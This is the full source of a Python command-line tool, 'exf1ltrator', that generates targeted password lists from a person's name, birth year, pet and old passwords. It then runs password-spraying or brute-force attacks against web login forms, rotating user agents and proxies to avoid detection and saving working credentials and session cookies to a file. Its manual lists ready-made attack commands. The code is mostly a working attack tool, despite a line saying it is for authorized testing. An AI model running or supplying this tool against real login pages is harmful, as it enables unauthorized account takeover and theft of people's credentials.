#!/usr/bin/env python3

#exf1ltrator- Smart bruteforcer and password sprayer
#Built for Authorized security testing and portfolio demonstration


import argparse
import json
import os
import random
import string
import sys
import time
from datetime import datetime
from pathlib import Path
from typing import List, Dict, Optional
from urllib.parse import urlparse

# Optional dependencines user doesnt need them, core functioanlity still works
try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

try:
    from bs4 import BeautifulSoup
    HAS_BS4 = True
except ImportError:
    HAS_BS4 = False


# Constants and defaults

DUMP_FILE = "successful_logins.json"
DEFAULT_UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
]

COMMON_PASS_SUFFIXES = ["", "123", "1234", "12345", "1", "12", "!", "@", "#", "2023", "2024", "2025", "2026"]
COMMON_PREFIXES = ["", "the", "my", "its"]

# 
# helper functions
# 

def load_lines(path: str) -> List[str]:
    if not path or not os.path.isfile(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [line.strip() for line in f if line.strip()]


def save_lines(path: str, lines: List[str]):
    with open(path, "w", encoding="utf-8") as f:
        for line in lines:
            f.write(line + "\n")


def random_ua() -> str:
    return random.choice(DEFAULT_UA_LIST)


def jitter_sleep(base: float, jitter: float = 1.5):
    delay = base + random.uniform(0, jitter)
    time.sleep(max(0.1, delay))


def resolve_ip(url: str) -> str:
    try:
        import socket
        host = urlparse(url).hostname
        if host:
            return socket.gethostbyname(host)
    except Exception:
        pass
    return "unknown"


# 
# Smart pass geneeration , creates high quality password guesses instead of random bruteforcing

def leetspeak(word: str) -> List[str]:
    table = str.maketrans({"a": "@", "e": "3", "i": "1", "o": "0", "s": "$", "A": "@", "E": "3", "I": "1", "O": "0", "S": "$"})
    variants = [word, word.translate(table)]
    # light extra variants
    if len(word) > 2:
        variants.append(word.capitalize())
        variants.append(word.upper())
    return list(set(variants))


def generate_general(count: int = 5000) -> List[str]:
    """Generate common human-like passwords ranked roughly by likelihood."""
    base_words = [
        "password", "admin", "welcome", "qwerty", "letmein", "monkey", "dragon",
        "master", "login", "abc123", "iloveyou", "princess", "football", "baseball",
        "soccer", "hockey", "access", "shadow", "sunshine", "whatever", "trustno1",
        "batman", "superman", "michael", "jennifer", "joshua", "andrew", "jordan",
        "hunter", "buster", "pepper", "robert", "matthew", "daniel", "thomas",
        "charlie", "michelle", "love", "hello", "freedom", "whatever", "qazwsx",
        "mustang", "shadow", "master", "jennifer", "hunter", "buster", "soccer",
        "tigger", "hockey", "pepper", "111111", "baseball", "mustang", "access",
        "shadow", "michael", "superman", "batman", "trustno1", "ranger", "buster",
        "thomas", "robert", "soccer", "hockey", "killer", "jordan", "jennifer",
        "hunter", "computer", "michelle", "charlie", "andrew", "matthew", "access",
        "tigger", "charlie", "pepper", "shadow", "mustang", "jennifer", "michael","qwerty"
    ]

    years = [str(y) for y in range(1985, 2027)]
    results = set()

    # simple wordplay for passgen
    for w in base_words:
        results.add(w)
        results.add(w.capitalize())
        results.add(w.upper())
        for s in ["", "1", "12", "123", "1234", "!", "@", "#", "!!", "123!", "1!"]:
            results.add(w + s)
            results.add(w.capitalize() + s)

    # year combos
    for w in base_words:
        for y in years:
            results.add(w + y)
            results.add(w.capitalize() + y)
            results.add(w + y + "!")
            results.add(w.capitalize() + y + "!")

    # number patterns
    for i in range(0, 10000):
        results.add(f"pass{i}")
        results.add(f"admin{i}")
        results.add(f"user{i}")
        results.add(f"login{i}")
        if i < 1000:
            results.add(f"password{i}")
            results.add(f"welcome{i}")

    #  extras
    walks = ["qwerty", "qwertyuiop", "asdfgh", "asdfghjkl", "zxcvbn", "zxcvbnm",
             "1q2w3e", "1q2w3e4r", "qazwsx", "qazwsxedc", "123456", "1234567",
             "12345678", "123456789", "1234567890", "abc123", "abcd1234"]
    for w in walks:
        results.add(w)
        results.add(w.capitalize())
        for y in ["", "1", "12", "123", "!", "2024", "2025", "2026"]:
            results.add(w + y)

    ranked = list(results)
    random.shuffle(ranked)
    return ranked[:count]


def generate_targeted(info: Dict[str, str], count: int = 3000) -> List[str]:
    """Generate passwords using personal information."""
    results = set()

    names = []
    for key in ["name", "firstname", "lastname", "username", "nick"]:
        if info.get(key):
            names.append(info[key].lower().strip())

    extras = []
    for key in ["pet", "partner", "kid", "city", "company", "team"]:
        if info.get(key):
            extras.append(info[key].lower().strip())

    years = []
    if info.get("birthyear"):
        years.append(info["birthyear"])
    if info.get("year"):
        years.append(info["year"])
    years += [str(y) for y in range(2018, 2027)]

    # base combos
    bases = names + extras
    for b in bases:
        if not b:
            continue
        for v in leetspeak(b):
            results.add(v)
            results.add(v.capitalize())
            for s in COMMON_PASS_SUFFIXES:
                results.add(v + s)
                results.add(v.capitalize() + s)
            for y in years:
                results.add(v + y)
                results.add(v.capitalize() + y)
                results.add(v + y + "!")

    # name + extra crap
    for n in names:
        for e in extras:
            results.add(n + e)
            results.add(n + e + "123")
            results.add(n.capitalize() + e)

    # old passwords mutations
    if info.get("old"):
        for old in info["old"].split(","):
            old = old.strip()
            if old:
                results.add(old)
                for v in leetspeak(old):
                    results.add(v)
                    results.add(v + "1")
                    results.add(v + "!")

    ranked = list(results)
    random.shuffle(ranked)
    return ranked[:count]


def mutate_wordlist(path: str, count: int = 5000) -> List[str]:
    words = load_lines(path)
    results = set(words)

    for w in words[:2000]:  # limit work
        for v in leetspeak(w):
            results.add(v)
            results.add(v.capitalize())
            for s in ["1", "12", "123", "!", "2024", "2025", "2026"]:
                results.add(v + s)

    ranked = list(results)
    random.shuffle(ranked)
    return ranked[:count]



# login-form detection 


def detect_login_form(html: str) -> Dict[str, str]:
    #this is a work in progress as it only finds subdomainds after redirecting like 
    #dashboard, home, account, profile, logout, welcome
    #need to figure out how to make it dynamic
    """ basic heuristic form detection find and returns field names like username and password ."""
    result = {
        "username_field": "username",
        "password_field": "password",
        "submit": None
    }

    if not HAS_BS4:
        return result

    try:
        soup = BeautifulSoup(html, "html.parser")
        forms = soup.find_all("form")
        for form in forms:
            inputs = form.find_all("input")
            user_cand = None
            pass_cand = None
            for inp in inputs:
                itype = (inp.get("type") or "").lower()
                name = inp.get("name") or inp.get("id") or ""
                name_l = name.lower()

                if itype == "password":
                    pass_cand = name
                elif itype in ("text", "email") and any(x in name_l for x in ["user", "email", "login", "name", "id"]):
                    user_cand = name
                elif itype in ("text", "email") and not user_cand:
                    user_cand = name

            if pass_cand:
                result["password_field"] = pass_cand
                if user_cand:
                    result["username_field"] = user_cand
                break
    except Exception:
        pass

    return result



# attack engine bakcend


def try_login(session, url: str, username: str, password: str,
              user_field: str, pass_field: str,
              proxies: Optional[Dict] = None) -> Dict:

    headers = {
        "User-Agent": random_ua(),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Connection": "keep-alive",
    }

    data = {
        user_field: username,
        pass_field: password,
    }

    try:
        resp = session.post(url, data=data, headers=headers,
                            proxies=proxies, timeout=12, allow_redirects=True)

        success = False
        # very rough success signals
        if resp.status_code in (200, 302, 303):
            text = resp.text.lower()
            final = resp.url.lower()
            if any(x in final for x in ["dashboard", "home", "account", "profile", "logout", "welcome"]):
                success = True
            if any(x in text for x in ["logout", "sign out", "my account", "welcome back"]):
                success = True
            if "invalid" in text or "incorrect" in text or "failed" in text:
                success = False

        return {
            "success": success,
            "status": resp.status_code,
            "final_url": resp.url,
            "cookies": dict(session.cookies),
            "ua": headers["User-Agent"]
        }
    except Exception as e:
        return {"success": False, "error": str(e)}


def run_attack(url: str, usernames: List[str], passwords: List[str],
               mode: str = "spray", delay: float = 1.5,
               proxy_list: List[str] = None, dump: bool = False) -> List[Dict]:

    if not HAS_REQUESTS:
        print("[!] requests library not installed. Run: pip install requests")
        return []

    session = requests.Session()
    successes = []

    # get form fields once
    try:
        r = session.get(url, timeout=10, headers={"User-Agent": random_ua()})
        fields = detect_login_form(r.text)
    except Exception:
        fields = {"username_field": "username", "password_field": "password"}

    print(f"[*] Form fields -> user: {fields['username_field']} | pass: {fields['password_field']}")
    print(f"[*] Mode: {mode} | Targets: {len(usernames)} users x {len(passwords)} passwords")

    proxies = None
    proxy_idx = 0

    if mode == "spray":
        # try password across all usernames as in a pasword spray attack
        for pwd in passwords:
            for user in usernames:
                if proxy_list:
                    p = proxy_list[proxy_idx % len(proxy_list)]
                    proxies = {"http": p, "https": p}
                    proxy_idx += 1

                result = try_login(session, url, user, pwd,
                                   fields["username_field"], fields["password_field"],
                                   proxies)

                if result.get("success"):
                    entry = {
                        "timestamp": datetime.now().isoformat(),
                        "url": url,
                        "ip": resolve_ip(url),
                        "username": user,
                        "password": pwd,
                        "final_url": result.get("final_url"),
                        "status": result.get("status"),
                        "user_agent": result.get("ua"),
                        "cookies": result.get("cookies", {})
                    }
                    successes.append(entry)
                    print(f"[+] SUCCESS  {user}:{pwd}")
                    if dump:
                        append_dump(entry)
                else:
                    print(f"[-] fail     {user}:{pwd}")

                jitter_sleep(delay)

    else:  # full brute attack mode rahhhhhhh
        for user in usernames:
            for pwd in passwords:
                if proxy_list:
                    p = proxy_list[proxy_idx % len(proxy_list)]
                    proxies = {"http": p, "https": p}
                    proxy_idx += 1

                result = try_login(session, url, user, pwd,
                                   fields["username_field"], fields["password_field"],
                                   proxies)

                if result.get("success"):
                    entry = {
                        "timestamp": datetime.now().isoformat(),
                        "url": url,
                        "ip": resolve_ip(url),
                        "username": user,
                        "password": pwd,
                        "final_url": result.get("final_url"),
                        "status": result.get("status"),
                        "user_agent": result.get("ua"),
                        "cookies": result.get("cookies", {})
                    }
                    successes.append(entry)
                    print(f"[+] SUCCESS  {user}:{pwd}")
                    if dump:
                        append_dump(entry)
                else:
                    print(f"[-] fail     {user}:{pwd}")

                jitter_sleep(delay)

    return successes



# login dump functions
def append_dump(entry: Dict):
    data = []
    if os.path.isfile(DUMP_FILE):
        try:
            with open(DUMP_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
        except Exception:
            data = []
    data.append(entry)
    with open(DUMP_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)


def show_dump_all():
    if not os.path.isfile(DUMP_FILE):
        print("[*]Empty list")
        return

    with open(DUMP_FILE, "r", encoding="utf-8") as f:
        data = json.load(f)

    if not data:
        print("[*] Dump file is empty.")
        return

    print(f"\n=== Successful Logins ({len(data)}) ===\n")
    for i, e in enumerate(data, 1):
        print(f"[{i}] {e.get('timestamp')}")
        print(f"    URL      : {e.get('url')}")
        print(f"    IP       : {e.get('ip')}")
        print(f"    Username : {e.get('username')}")
        print(f"    Password : {e.get('password')}")
        print(f"    Final URL: {e.get('final_url')}")
        print(f"    Status   : {e.get('status')}")
        print()



# help guide/ -man manual

def print_manual():
    man = """
exf1ltrator- smart password generator + web login tester

USAGE
  python exf1ltrator.py [options]

MAIN MODES (-m / --mode)
  generate     Create smart password lists
  attack       Attack a web login form
  hybrid       Generate passwords then attack with them

FLAGS
  -m, --mode          Mode to run (generate|attack|hybrid)
  -u, --url           Target login URL
  -U, --usernames     file wordlist with usernames (one per line)
  -P, --passwords     Same but with passwords (one per line)
  -o, --output        Output file for generated passwords
  -c, --count         How many passwords to generate (default 3000)
  -d, --delay         Base delay between attempts in seconds (default 1.5s)
  --proxy             File with proxy (one per line)
  --spray             Use password spraying (default for attack)
  --brute             Use full brute force (user and pass)
  -dump               Save successful logins to disk
  -dump /all          Show all saved successful logins
  -man                Show this manual

 SUB-FLAGS
  --targeted          Enable targeted generation
  --name              Target first/last name or username
  --birthyear         Birth year
  --pet               Pet name
  --company           Company name
  --old               Comma separated old passwords
  --mutate            Mutate an existing wordlist (pass path with -P)

EXAMPLES
  # generate [NUM] general passwords and makes a wordlist
  python exf1ltrator.py -m generate -c [NUM] -o wordlist.txt

  # targeted generation cmd
  python exf1ltrator.py -m generate --targeted --name Lana --birthyear 2005 --pet cat -c 2000 -o targeted.txt

  # Password Spraying Cmd
  python exf1ltrator.py -m attack -u https://target.com/login -U users.txt -P pass.txt --spray -d 2 -dump

  # Hybrid cmd (generate targeted passwords in wordlist then use that wordlist to start attack)
  python mexf1ltrator.py -m hybrid -u https://target.com/login -U users.txt --targeted --name lana --birthyear 2005 -c 1500 --spray -dump

  # revisit successful logins
  python exf1ltrator.py -dump /all
"""
    print(man)


# main func


def main():
    parser = argparse.ArgumentParser(add_help=False)
    parser.add_argument("-m", "--mode", choices=["generate", "attack", "hybrid"], default=None)
    parser.add_argument("-u", "--url", default=None)
    parser.add_argument("-U", "--usernames", default=None)
    parser.add_argument("-P", "--passwords", default=None)
    parser.add_argument("-o", "--output", default="passwords.txt")
    parser.add_argument("-c", "--count", type=int, default=3000)
    parser.add_argument("-d", "--delay", type=float, default=1.5)
    parser.add_argument("--proxy", default=None)
    parser.add_argument("--spray", action="store_true", default=True)
    parser.add_argument("--brute", action="store_true")
    parser.add_argument("-dump", nargs="?", const=True, default=False)
    parser.add_argument("-man", action="store_true")
    parser.add_argument("--targeted", action="store_true")
    parser.add_argument("--name", default=None)
    parser.add_argument("--birthyear", default=None)
    parser.add_argument("--pet", default=None)
    parser.add_argument("--company", default=None)
    parser.add_argument("--old", default=None)
    parser.add_argument("--mutate", action="store_true")

    args = parser.parse_args()

    # special dump view
    if args.dump == "/all" or (isinstance(args.dump, str) and args.dump.lower() == "/all"):
        show_dump_all()
        return

    if args.man or len(sys.argv) == 1:
        print_manual()
        return

    if not args.mode:
        print("[-] You must specify a mode with -m")
        print("    Use -man to see usage")
        return

    #  generate 
    if args.mode == "generate":
        if args.mutate:
            if not args.passwords:
                print("[-] mutate needs a wordlist use -P")
                return
            print("[*] Mutating wordlist...")
            pwds = mutate_wordlist(args.passwords, args.count)
        elif args.targeted:
            info = {
                "name": args.name or "",
                "birthyear": args.birthyear or "",
                "pet": args.pet or "",
                "company": args.company or "",
                "old": args.old or ""
            }
            print("[*] generating targeted passwords, wait")
            pwds = generate_targeted(info, args.count)
        else:
            print("[*] Generating general passwords,wait")
            pwds = generate_general(args.count)

        save_lines(args.output, pwds)
        print(f"[+] Wrote {len(pwds)} passwords -> {args.output}")
        return

    #  hybrid attack mode
    if args.mode in ("attack", "hybrid"):
        if not args.url:
            print("[-] Attack or hybrid requires  --url")
            return

        usernames = load_lines(args.usernames) if args.usernames else ["admin"]
        if not usernames:
            usernames = ["admin"]

        if args.mode == "hybrid":
            # generate first
            if args.targeted:
                info = {
                    "name": args.name or "",
                    "birthyear": args.birthyear or "",
                    "pet": args.pet or "",
                    "company": args.company or "",
                    "old": args.old or ""
                }
                print("[*] Hybrid: generating targeted list of passes, wait")
                passwords = generate_targeted(info, args.count)
            else:
                print("[*] Hybrid: generating general list of passes,wait ")
                passwords = generate_general(args.count)
            # also save it
            save_lines(args.output, passwords)
            print(f"[+] Generated {len(passwords)} passwords -> {args.output}")
        else:
            passwords = load_lines(args.passwords) if args.passwords else []
            if not passwords:
                print("[-] no password list given. switch to hybrid mode")
                return

        proxy_list = load_lines(args.proxy) if args.proxy else []

        attack_mode = "brute" if args.brute else "spray"

        print(f"[*] Starting attack on {args.url}")
        run_attack(
            url=args.url,
            usernames=usernames,
            passwords=passwords,
            mode=attack_mode,
            delay=args.delay,
            proxy_list=proxy_list,
            dump=bool(args.dump)
        )
        return


if __name__ == "__main__":
    main()
